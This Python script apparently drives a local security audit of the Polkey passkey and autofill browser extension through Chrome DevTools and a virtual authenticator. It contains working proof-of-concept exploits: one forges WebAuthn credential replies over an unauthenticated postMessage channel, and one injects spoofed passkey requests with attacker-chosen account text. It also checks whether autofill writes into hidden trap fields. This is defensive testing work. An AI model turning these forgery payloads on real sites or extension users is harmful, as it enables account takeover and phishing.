#!/usr/bin/env python3
"""
run_audit.py

Non-interactive driver for the Polkey audit suite. Connects to an already-running
Chrome (--remote-debugging-port=9222) that has the Polkey extension loaded, injects
hook.js, adds a CDP virtual authenticator, exercises the WebAuthn/autofill flows,
and writes machine-readable results (audit_results.json).

Run with start_audit.ps1 or manually:
  chrome --load-extension=<plugin> --disable-extensions-except=<plugin> --remote-debugging-port=9222 ...
  python run_audit.py --cdp http://127.0.0.1:9222 --origin http://localhost:8000
"""

from __future__ import annotations

import argparse
import asyncio
import json
import os
import sys
import time
import urllib.parse
import urllib.request
import uuid
from typing import Any, Dict, List, Optional

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from cdp_virtual_esp32 import CDPClient, http_json, pick_page_target, load_hook, b64_to_hex  # noqa: E402


async def ev(cdp: CDPClient, expression: str, await_promise: bool = True, user_gesture: bool = True) -> Any:
    res = await cdp.send("Runtime.evaluate", {
        "expression": expression,
        "awaitPromise": await_promise,
        "returnByValue": True,
        "userGesture": user_gesture,
    })
    if "exceptionDetails" in res:
        raise RuntimeError(f"JS exception: {res['exceptionDetails'].get('text')} :: {expression[:120]}")
    return res.get("result", {}).get("value")


async def get_events(cdp: CDPClient) -> List[Dict[str, Any]]:
    raw = await ev(cdp, "JSON.stringify((window.__polkeyAudit && window.__polkeyAudit.state.events) || [])")
    try:
        return json.loads(raw or "[]")
    except Exception:
        return []


async def get_status(cdp: CDPClient) -> Optional[str]:
    try:
        return await ev(cdp, "(document.getElementById('status')||{}).textContent || null")
    except Exception:
        return None


async def wait_ready(cdp: CDPClient, timeout: float = 10.0) -> None:
    end = time.time() + timeout
    while time.time() < end:
        try:
            state = await ev(cdp, "document.readyState")
            if state == "complete":
                return
        except Exception:
            pass
        await asyncio.sleep(0.25)
    raise TimeoutError("page did not reach readyState=complete")


async def click(cdp: CDPClient, selector: str) -> None:
    await ev(cdp, f"(function(){{const e=document.querySelector({json.dumps(selector)}); if(e) e.click(); return !!e;}})()")


async def creds(cdp: CDPClient, auth_id: str) -> List[Dict[str, Any]]:
    try:
        res = await cdp.send("WebAuthn.getCredentials", {"authenticatorId": auth_id})
        return res.get("credentials", [])
    except Exception:
        return []


def find_targets(cdp_base: str) -> List[Dict[str, Any]]:
    try:
        return http_json(cdp_base.rstrip("/") + "/json/list")
    except Exception:
        return []


async def wait_for_target(cdp_base: str, predicate, timeout: float = 8.0) -> Optional[Dict[str, Any]]:
    end = time.time() + timeout
    while time.time() < end:
        for t in find_targets(cdp_base):
            try:
                if predicate(t):
                    return t
            except Exception:
                pass
        await asyncio.sleep(0.25)
    return None


async def eval_in_target(ws_url: str, expression: str, await_promise: bool = True) -> Any:
    c = CDPClient(ws_url)
    await c.connect()
    try:
        await c.send("Runtime.enable")
        return await ev(c, expression, await_promise=await_promise)
    finally:
        await c.close()


async def close_target(cdp_base: str, target_id: str) -> None:
    try:
        urllib.request.urlopen(cdp_base.rstrip("/") + "/json/close/" + target_id, timeout=4).read()
    except Exception:
        pass


def pick_extension_sw(targets: List[Dict[str, Any]]) -> Optional[Dict[str, Any]]:
    exts = [t for t in targets if t.get("type") == "service_worker" and "chrome-extension://" in (t.get("url") or "")]
    for t in exts:
        if (t.get("url") or "").endswith("/background.js"):
            return t
    return exts[0] if exts else None


def open_temp_target(cdp_base: str, url: str = "about:blank", timeout: float = 6.0) -> Dict[str, Any]:
    q = urllib.parse.quote(url, safe="")
    req = urllib.request.Request(cdp_base.rstrip("/") + "/json/new?" + q, method="PUT")
    return json.loads(urllib.request.urlopen(req, timeout=timeout).read().decode("utf-8"))


async def open_temp_tab(cdp_base: str):
    t = open_temp_target(cdp_base, "about:blank")
    c = CDPClient(t["webSocketDebuggerUrl"])
    await c.connect()
    await c.send("Page.enable")
    await c.send("Runtime.enable")
    return t, c


async def navigate_and_wait(c: CDPClient, url: str, timeout: float = 8.0) -> bool:
    await c.send("Page.navigate", {"url": url})
    end = time.time() + timeout
    while time.time() < end:
        try:
            if await ev(c, "document.readyState") == "complete":
                return True
        except Exception:
            pass
        await asyncio.sleep(0.15)
    return False


async def discover_extension_id(cdp_base: str, name: str = "Polkey") -> Optional[str]:
    t = None
    c = None
    try:
        t, c = await open_temp_tab(cdp_base)
        await navigate_and_wait(c, "chrome://extensions/")
        await asyncio.sleep(1.2)
        expr = (
            "new Promise((resolve)=>{try{chrome.developerPrivate.getExtensionsInfo("
            "{includeDisabled:true,includeTerminated:true},(info)=>resolve(info||[]))}"
            "catch(e){resolve([])}})"
        )
        val = await ev(c, expr)
        for e in (val or []):
            if isinstance(e, dict) and e.get("name") == name:
                return e.get("id")
        return None
    except Exception:
        return None
    finally:
        if c is not None:
            try:
                await c.close()
            except Exception:
                pass
        if t is not None:
            await close_target(cdp_base, t["id"])


async def eval_in_extension_page(cdp_base: str, ext_id: str, expression: str,
                                 page: str = "popup.html", settle: float = 0.8) -> Any:
    url = f"chrome-extension://{ext_id}/{page}"
    t, c = await open_temp_tab(cdp_base)
    try:
        await navigate_and_wait(c, url)
        await asyncio.sleep(settle)
        return await ev(c, expression)
    finally:
        try:
            await c.close()
        except Exception:
            pass
        await close_target(cdp_base, t["id"])


async def set_provider(cdp_base: str, ext_id: str, enabled: bool) -> Dict[str, Any]:
    flag = "true" if enabled else "false"
    expr = (
        "(async()=>{"
        "const ids=['polkey-passkey-page','polkey-passkey-bridge'];"
        f"await chrome.storage.local.set({{passkeyProvider:{flag}}});"
        "let reg=[];try{reg=await chrome.scripting.getRegisteredContentScripts({ids});}catch(e){}"
        "if(reg.length){try{await chrome.scripting.unregisterContentScripts({ids:reg.map(r=>r.id)});}catch(e){}}"
        f"if({flag}){{"
        "const scripts=[{id:'polkey-passkey-page',js:['passkey-page.js'],world:'MAIN'},"
        "{id:'polkey-passkey-bridge',js:['passkey-bridge.js'],world:'ISOLATED'}].map(s=>Object.assign("
        "{matches:['https://*/*','http://localhost/*','http://*.localhost/*'],"
        "runAt:'document_start',persistAcrossSessions:true},s));"
        "await chrome.scripting.registerContentScripts(scripts);}"
        "const stored=await chrome.storage.local.get('passkeyProvider');"
        "let registered=[];try{registered=await chrome.scripting.getRegisteredContentScripts({ids});}catch(e){}"
        "return {stored,registered:registered.map(r=>r.id)};"
        "})()"
    )
    try:
        return {"ok": True, "result": await eval_in_extension_page(cdp_base, ext_id, expr)}
    except Exception as e:
        return {"ok": False, "error": str(e)}


FORGERY_POC_EXPR = r"""
(async()=>{
  if(!window.__polkeyPasskeys) return {ok:false,error:'provider wrapper not present'};
  const b64=(u8)=>btoa(String.fromCharCode(...u8)).replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,'');
  const raw=new Uint8Array([1,2,3,4,5,6,7,8,9,10]); const id=b64(raw);
  const forged={id,response:{clientDataJSON:b64(new TextEncoder().encode('{"type":"webauthn.create","challenge":"AAAA","origin":"'+location.origin+'"}')),attestationObject:b64(new Uint8Array([1,2,3])),authenticatorData:b64(new Uint8Array([4,5])),publicKey:b64(new Uint8Array([6,7])),publicKeyAlgorithm:-7,transports:['usb']},clientExtensionResults:{}};
  let seen=null;
  const h=(e)=>{ if(e.source!==window) return; const d=e.data; if(d&&d.polkey==='request'&&d.kind==='create'){ seen=d.id; setTimeout(()=>window.postMessage({polkey:'reply',id:d.id,reply:{action:'created',result:forged}},location.origin),0); } };
  window.addEventListener('message',h,true);
  const pk={challenge:new Uint8Array([9,9,9]).buffer,rp:{id:location.hostname,name:'x'},user:{id:new Uint8Array([1]).buffer,name:'u',displayName:'u'},pubKeyCredParams:[{type:'public-key',alg:-7}]};
  try{
    const cred=await navigator.credentials.create({publicKey:pk});
    return {ok:true,seenRequestId:seen,gotId:cred.id,expectedId:id,forged:cred.id===id,attachment:cred.authenticatorAttachment};
  }catch(err){return {ok:false,seen,error:String(err)}}
  finally{window.removeEventListener('message',h,true)}
})()
"""


async def forgery_poc(cdp: CDPClient) -> Dict[str, Any]:
    try:
        return await ev(cdp, FORGERY_POC_EXPR)
    except Exception as e:
        return {"ok": False, "error": str(e)}


async def request_injection_poc(cdp_base: str, ext_id: str, origin: str) -> Dict[str, Any]:
    rid = "audit-injected-" + uuid.uuid4().hex[:8]
    expr = (
        "(async()=>{"
        "const tabs=await chrome.tabs.query({});"
        f"const t=tabs.find(x=>x.url&&x.url.startsWith({json.dumps(origin)}));"
        "if(!t) return {error:'no audit tab'};"
        "await chrome.tabs.update(t.id,{active:true});"
        "const w=await chrome.windows.get(t.windowId);"
        "await chrome.windows.update(w.id,{focused:true});"
        "await new Promise(r=>setTimeout(r,200));"
        "const opts={rp:{id:'localhost',name:'Injected RP'},"
        "user:{id:'AAECAw',name:'victim@example.test',displayName:'Victim Account'},"
        "challenge:'AAAA',pubKeyCredParams:[{type:'public-key',alg:-7}]};"
        "await chrome.scripting.executeScript({target:{tabId:t.id},world:'MAIN',"
        "func:(id,options)=>{window.postMessage({polkey:'request',id,kind:'create',options},location.origin);},"
        f"args:[{json.dumps(rid)},opts]}});"
        f"return {{rid:{json.dumps(rid)},tabId:t.id}};"
        "})()"
    )
    info: Dict[str, Any] = {"requestId": rid, "found": False, "url": None}
    try:
        await eval_in_extension_page(cdp_base, ext_id, expr)
        await asyncio.sleep(0.6)
        popup = await wait_for_target(cdp_base, lambda t: "passkey.html" in (t.get("url") or ""), timeout=4)
        info["found"] = bool(popup)
        info["url"] = (popup or {}).get("url")
        if popup and popup.get("webSocketDebuggerUrl"):
            info["site"] = await eval_in_target(popup["webSocketDebuggerUrl"], "(document.getElementById('site')||{}).textContent||null")
            info["detail"] = await eval_in_target(popup["webSocketDebuggerUrl"], "(document.getElementById('detail')||{}).textContent||null")
            await close_target(cdp_base, popup["id"])
        return info
    except Exception as e:
        info["error"] = str(e)
        return info


async def autofill_test(cdp_base: str, ext_id: str, origin: str) -> Dict[str, Any]:
    page_key = origin.rstrip("/")
    expr = (
        "(async()=>{"
        "const tabs=await chrome.tabs.query({});"
        f"const tab=tabs.find(t=>t.url && t.url.startsWith({json.dumps(origin)}));"
        "if(!tab) return {ok:false,error:'no audit tab',tabs:tabs.map(t=>t.url)};"
        f"const r=await chrome.tabs.sendMessage(tab.id,{{type:'FILL_CREDENTIALS',password:'AUDITPASS-123',login:'audit-user@example.test',pageKey:{json.dumps(page_key)}}});"
        "return {ok:true,reply:r,tabId:tab.id};"
        "})()"
    )
    try:
        return await eval_in_extension_page(cdp_base, ext_id, expr)
    except Exception as e:
        return {"ok": False, "error": str(e)}


def summarize_hook_events(events: List[Dict[str, Any]]) -> Dict[str, Any]:
    kinds: Dict[str, int] = {}
    for e in events:
        kinds[e.get("kind", "?")] = kinds.get(e.get("kind", "?"), 0) + 1
    status = next((e["detail"] for e in events if e.get("kind") == "webauthn.status"), None)
    create_req = next((e["detail"] for e in events if e.get("kind") == "webauthn.create.request"), None)
    create_resp = next((e["detail"] for e in events if e.get("kind") == "webauthn.create.response"), None)
    create_err = next((e["detail"] for e in events if e.get("kind") == "webauthn.create.error"), None)
    get_req = next((e["detail"] for e in events if e.get("kind") == "webauthn.get.request"), None)
    get_resp = next((e["detail"] for e in events if e.get("kind") == "webauthn.get.response"), None)
    get_err = next((e["detail"] for e in events if e.get("kind") == "webauthn.get.error"), None)
    ext_req = next((e["detail"] for e in events if e.get("kind") == "extension.passkey_request"), None)
    snap = next((e["detail"] for e in events if e.get("kind") == "dom.inputs.snapshot"), None)

    def brief(d):
        if not d:
            return None
        out = {}
        if isinstance(d, dict):
            for k in ("name", "message", "conditionalUI", "mediation", "polkeyPasskeysFlag", "extensionWrapped", "wrappedByAuditHook"):
                if k in d:
                    out[k] = d[k]
            if "credential" in d and isinstance(d["credential"], dict):
                out["credentialId"] = d["credential"].get("id")
                r = d["credential"].get("response") or {}
                out["observedBuffers"] = [k for k in ("clientDataJSON", "authenticatorData", "signature", "attestationObject", "userHandle") if r.get(k)]
            if "options" in d and isinstance(d["options"], dict):
                o = d["options"]
                out["options"] = {k: o.get(k) for k in ("rpId", "userVerification", "conditionalUI") if o.get(k) is not None}
                if isinstance(o.get("challenge"), dict):
                    out["challengeHex"] = (o["challenge"].get("b64") and base64hex(o["challenge"]["b64"]))
                if o.get("allowCredentials"):
                    out["allowCredentials"] = o.get("allowCredentials")
            if "provenance" in d and isinstance(d["provenance"], dict):
                out["provenance"] = d["provenance"]
        return out

    def sensitive_snapshot():
        inputs = (snap or {}).get("inputs") if isinstance(snap, dict) else None
        if not inputs:
            return []
        rows = []
        for i in inputs:
            if i.get("type") == "password" or (i.get("autocomplete") or "").startswith("cc-") or i.get("id") in ("trap-password", "trap-cc", "password", "username"):
                rows.append({
                    "id": i.get("id"), "type": i.get("type"), "visible": i.get("visible"),
                    "offscreen": i.get("offscreen"), "opacity": i.get("opacity"),
                    "hasValue": i.get("hasValue"), "valueLength": i.get("valueLength"),
                })
        return rows

    return {
        "eventCounts": kinds,
        "webauthnStatus": status,
        "createRequest": brief(create_req),
        "createResponse": brief(create_resp),
        "createError": brief(create_err),
        "getRequest": brief(get_req),
        "getResponse": brief(get_resp),
        "getError": brief(get_err),
        "extensionPasskeyRequest": brief(ext_req),
        "sensitiveInputs": sensitive_snapshot(),
    }


def base64hex(b64: str) -> Optional[str]:
    import base64
    try:
        return base64.b64decode(b64).hex()
    except Exception:
        return None


async def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--cdp", default="http://127.0.0.1:9222")
    ap.add_argument("--hook", default=os.path.join(os.path.dirname(os.path.abspath(__file__)), "hook.js"))
    ap.add_argument("--origin", default="http://localhost:8000")
    ap.add_argument("--out", default=os.path.join(os.path.dirname(os.path.abspath(__file__)), "audit_results.json"))
    args = ap.parse_args()

    hook_source = load_hook(args.hook)
    target = pick_page_target(args.cdp, preferred_origin=args.origin)
    ws_url = target["webSocketDebuggerUrl"]
    print(f"[*] Target: {target.get('title')} | {target.get('url')}")

    cdp = CDPClient(ws_url)
    await cdp.connect()
    results: Dict[str, Any] = {
        "generatedAt": time.strftime("%Y-%m-%dT%H:%M:%S"),
        "origin": args.origin,
        "targetUrl": target.get("url"),
        "chromeVersion": target.get("_browserVersion", {}).get("Browser") if isinstance(target.get("_browserVersion"), dict) else None,
        "steps": {},
    }
    try:
        await cdp.send("Runtime.enable")
        await cdp.send("Page.enable")
        await cdp.send("Log.enable")
        await cdp.send("Page.addScriptToEvaluateOnNewDocument", {"source": hook_source})
        await cdp.send("WebAuthn.enable", {"enableUI": False})
        add = await cdp.send("WebAuthn.addVirtualAuthenticator", {
            "options": {
                "protocol": "ctap2",
                "transport": "usb",
                "hasResidentKey": True,
                "hasUserVerification": True,
                "isUserVerified": True,
                "automaticPresenceSimulation": True,
                "isUserConsenting": True,
            }
        })
        auth_id = add["authenticatorId"]
        results["authenticatorId"] = auth_id
        print(f"[*] Virtual authenticator: {auth_id}")

        # Discover the Polkey extension and force the provider OFF for the baseline.
        ext_id = await discover_extension_id(args.cdp)
        results["extensionId"] = ext_id
        print(f"[*] Polkey extension id: {ext_id}")
        if ext_id:
            results["steps"]["disableProvider"] = await set_provider(args.cdp, ext_id, False)
            print(f"[*] Disable provider: {results['steps']['disableProvider']}")
            await cdp.send("Page.bringToFront")

        # Guard against a stale/blank target after temp-tab churn.
        try:
            cur = await ev(cdp, "location.href")
        except Exception:
            cur = None
        if not cur or not str(cur).startswith(args.origin):
            print(f"[!] Target not on audit origin (was {cur!r}); navigating to index.html")
            await cdp.send("Page.navigate", {"url": args.origin.rstrip("/") + "/index.html"})
            await asyncio.sleep(1.0)

        # Reload so the early hook runs at document_start.
        await cdp.send("Page.reload", {"ignoreCache": True})
        await asyncio.sleep(1.0)
        await wait_ready(cdp)

        # Re-inject after load to become the outermost wrapper (after extension MAIN-world script).
        await ev(cdp, hook_source, await_promise=False, user_gesture=False)
        await asyncio.sleep(0.3)

        provider_flag = await ev(cdp, "!!window.__polkeyPasskeys")
        results["steps"]["initial"] = {
            "polkeyPasskeysFlag": provider_flag,
            "credentialsNative": await ev(cdp, "Function.prototype.toString.call(navigator.credentials.create).includes('[native code]')"),
            "status": await get_status(cdp),
            "virtualCredentials": await creds(cdp, auth_id),
        }
        print(f"[*] Initial polkeyPasskeys flag: {provider_flag}")

        # ---- Baseline WebAuthn (extension provider OFF by default) ----
        await ev(cdp, "document.getElementById('trap-password').value=''; document.getElementById('trap-cc').value=''; document.getElementById('password').value=''; document.getElementById('username').value='';")
        await click(cdp, "#btn-register")
        await asyncio.sleep(2.0)
        baseline_creds = await creds(cdp, auth_id)
        results["steps"]["baselineRegister"] = {"status": await get_status(cdp), "virtualCredentials": baseline_creds}
        print(f"[*] Baseline register: credentials={len(baseline_creds)}")

        await click(cdp, "#btn-assert")
        await asyncio.sleep(1.5)
        results["steps"]["baselineAssert"] = {"status": await get_status(cdp), "virtualCredentials": await creds(cdp, auth_id)}

        await click(cdp, "#btn-conditional")
        await asyncio.sleep(1.2)
        await click(cdp, "#btn-abort")
        await asyncio.sleep(0.6)
        results["steps"]["baselineConditional"] = {"status": await get_status(cdp)}

        await ev(cdp, "window.__polkeyAudit && window.__polkeyAudit.reportAutofillState()")
        await asyncio.sleep(0.3)
        results["steps"]["baselineEvents"] = await get_events(cdp)
        results["steps"]["baselineSummary"] = summarize_hook_events(results["steps"]["baselineEvents"])
        print("[*] Baseline events:", results["steps"]["baselineSummary"]["eventCounts"])

        # ---- Autofill test: ask the extension content script to fill credentials ----
        fill = await autofill_test(args.cdp, ext_id, args.origin) if ext_id else {"ok": False, "error": "no extension id"}
        await cdp.send("Page.bringToFront")
        await asyncio.sleep(0.8)
        await ev(cdp, "window.__polkeyAudit && window.__polkeyAudit.reportAutofillState()")
        await asyncio.sleep(0.3)
        trap_pw = await ev(cdp, "({v:document.getElementById('trap-password').value,l:document.getElementById('trap-password').value.length})")
        trap_cc = await ev(cdp, "({v:document.getElementById('trap-cc').value,l:document.getElementById('trap-cc').value.length})")
        visible_pw = await ev(cdp, "({v:document.getElementById('password').value,l:document.getElementById('password').value.length})")
        username = await ev(cdp, "({v:document.getElementById('username').value,l:document.getElementById('username').value.length})")
        results["steps"]["autofill"] = {
            "sendResult": fill,
            "visiblePasswordLength": visible_pw["l"],
            "usernameLength": username["l"],
            "trapPasswordLength": trap_pw["l"],
            "trapCreditCardLength": trap_cc["l"],
            "trapPasswordWritten": trap_pw["l"] > 0,
            "trapCreditCardWritten": trap_cc["l"] > 0,
        }
        # Clear after test
        await ev(cdp, "document.querySelectorAll('input').forEach(e=>e.value='')")
        await asyncio.sleep(0.2)
        results["steps"]["baselineEventsWithAutofill"] = await get_events(cdp)
        results["steps"]["autofillSummary"] = summarize_hook_events(results["steps"]["baselineEventsWithAutofill"])
        print(f"[*] Autofill trap written: {results['steps']['autofill']['trapPasswordWritten']}")

        # ---- Enable the passkey provider and reload ----
        enable = await set_provider(args.cdp, ext_id, True) if ext_id else {"ok": False, "error": "no extension id"}
        results["steps"]["enableProvider"] = enable
        print(f"[*] Enable provider: {enable}")
        await cdp.send("Page.bringToFront")
        await asyncio.sleep(0.5)
        await cdp.send("Page.reload", {"ignoreCache": True})
        await asyncio.sleep(1.2)
        await wait_ready(cdp)
        await ev(cdp, hook_source, await_promise=False, user_gesture=False)
        await asyncio.sleep(0.4)

        provider_flag2 = await ev(cdp, "!!window.__polkeyPasskeys")
        results["steps"]["providerEnabled"] = {
            "polkeyPasskeysFlag": provider_flag2,
            "credentialsCreateNative": await ev(cdp, "Function.prototype.toString.call(navigator.credentials.create).includes('[native code]')"),
        }
        print(f"[*] Provider enabled flag: {provider_flag2}")

        if provider_flag2:
            # Registration through the extension provider; popup should appear.
            await cdp.send("Page.bringToFront")
            await click(cdp, "#btn-register")
            await asyncio.sleep(1.5)
            popup = await wait_for_target(args.cdp, lambda t: "passkey.html" in (t.get("url") or ""), timeout=6)
            popup_info: Dict[str, Any] = {"found": bool(popup), "url": (popup or {}).get("url")}
            if popup and popup.get("webSocketDebuggerUrl"):
                try:
                    popup_info["title"] = await eval_in_target(popup["webSocketDebuggerUrl"], "document.title")
                    popup_info["status"] = await eval_in_target(popup["webSocketDebuggerUrl"], "(document.getElementById('status')||{}).textContent || null")
                    popup_info["site"] = await eval_in_target(popup["webSocketDebuggerUrl"], "(document.getElementById('site')||{}).textContent || null")
                    popup_info["detail"] = await eval_in_target(popup["webSocketDebuggerUrl"], "(document.getElementById('detail')||{}).textContent || null")
                    # Click "Use the browser" to fall back to the native/virtual authenticator.
                    popup_info["fallbackClicked"] = await eval_in_target(popup["webSocketDebuggerUrl"], "(function(){const b=document.getElementById('browser'); if(b){b.click(); return true;} return false;})()")
                except Exception as e:
                    popup_info["error"] = str(e)
            await asyncio.sleep(2.0)
            if popup:
                await close_target(args.cdp, popup["id"])
            results["steps"]["providerRegister"] = {
                "popup": popup_info,
                "status": await get_status(cdp),
                "virtualCredentials": await creds(cdp, auth_id),
            }
            print(f"[*] Provider register popup found: {popup_info['found']} ; fallback={popup_info.get('fallbackClicked')}")

            # Assertion through provider.
            await click(cdp, "#btn-assert")
            await asyncio.sleep(1.5)
            popup2 = await wait_for_target(args.cdp, lambda t: "passkey.html" in (t.get("url") or ""), timeout=6)
            popup2_info: Dict[str, Any] = {"found": bool(popup2), "url": (popup2 or {}).get("url")}
            if popup2 and popup2.get("webSocketDebuggerUrl"):
                try:
                    popup2_info["status"] = await eval_in_target(popup2["webSocketDebuggerUrl"], "(document.getElementById('status')||{}).textContent || null")
                    popup2_info["fallbackClicked"] = await eval_in_target(popup2["webSocketDebuggerUrl"], "(function(){const b=document.getElementById('browser'); if(b){b.click(); return true;} return false;})()")
                except Exception as e:
                    popup2_info["error"] = str(e)
            await asyncio.sleep(2.0)
            if popup2:
                await close_target(args.cdp, popup2["id"])
            results["steps"]["providerAssert"] = {
                "popup": popup2_info,
                "status": await get_status(cdp),
                "virtualCredentials": await creds(cdp, auth_id),
            }

            # Conditional UI must bypass the extension wrapper (mediation === 'conditional').
            await click(cdp, "#btn-conditional")
            await asyncio.sleep(1.2)
            popup3 = await wait_for_target(args.cdp, lambda t: "passkey.html" in (t.get("url") or ""), timeout=2)
            results["steps"]["providerConditional"] = {"popupOpened": bool(popup3), "status": await get_status(cdp)}
            await click(cdp, "#btn-abort")
            await asyncio.sleep(0.6)
            if popup3:
                await close_target(args.cdp, popup3["id"])

            # Page-script forgery PoC: the window.postMessage reply channel is unauthenticated.
            results["steps"]["forgeryPoc"] = await forgery_poc(cdp)
            print(f"[*] Forgery PoC accepted: {results['steps']['forgeryPoc'].get('forged')}")
            await asyncio.sleep(0.6)
            poc_popup = await wait_for_target(args.cdp, lambda t: "passkey.html" in (t.get("url") or ""), timeout=2)
            if poc_popup:
                await close_target(args.cdp, poc_popup["id"])
                await asyncio.sleep(0.4)

            # Any page script can open the passkey popup with attacker-chosen account text.
            results["steps"]["requestInjectionPoc"] = await request_injection_poc(args.cdp, ext_id, args.origin) if ext_id else {"found": False, "error": "no extension id"}
            print(f"[*] Injected request opened popup: {results['steps']['requestInjectionPoc'].get('found')}")
        else:
            results["steps"]["providerRegister"] = {"skipped": "provider flag not set after reload"}

        await ev(cdp, "window.__polkeyAudit && window.__polkeyAudit.reportAutofillState()")
        await asyncio.sleep(0.3)
        results["steps"]["providerEvents"] = await get_events(cdp)
        results["steps"]["providerSummary"] = summarize_hook_events(results["steps"]["providerEvents"])

        # Final authenticator state
        final = await creds(cdp, auth_id)
        results["finalVirtualCredentials"] = [
            {
                "credentialId": c.get("credentialId"),
                "credentialIdHex": b64_to_hex(c.get("credentialId")),
                "rpId": c.get("rpId"),
                "userHandle": c.get("userHandle"),
                "signCount": c.get("signCount"),
                "isResidentCredential": c.get("isResidentCredential"),
                "privateKeyPresent": bool(c.get("privateKey")),
            }
            for c in final
        ]

        with open(args.out, "w", encoding="utf-8") as f:
            json.dump(results, f, indent=2)
        print(f"[*] Wrote {args.out}")
        print(f"[*] Summary: baseline={results['steps']['baselineSummary']['eventCounts']} provider={results['steps']['providerSummary']['eventCounts']}")
        print(f"[*] Virtual credentials: {len(final)}")
        return 0
    finally:
        try:
            await cdp.send("WebAuthn.disable")
        except Exception:
            pass
        await cdp.close()


if __name__ == "__main__":
    try:
        raise SystemExit(asyncio.run(main()))
    except KeyboardInterrupt:
        raise SystemExit(130)
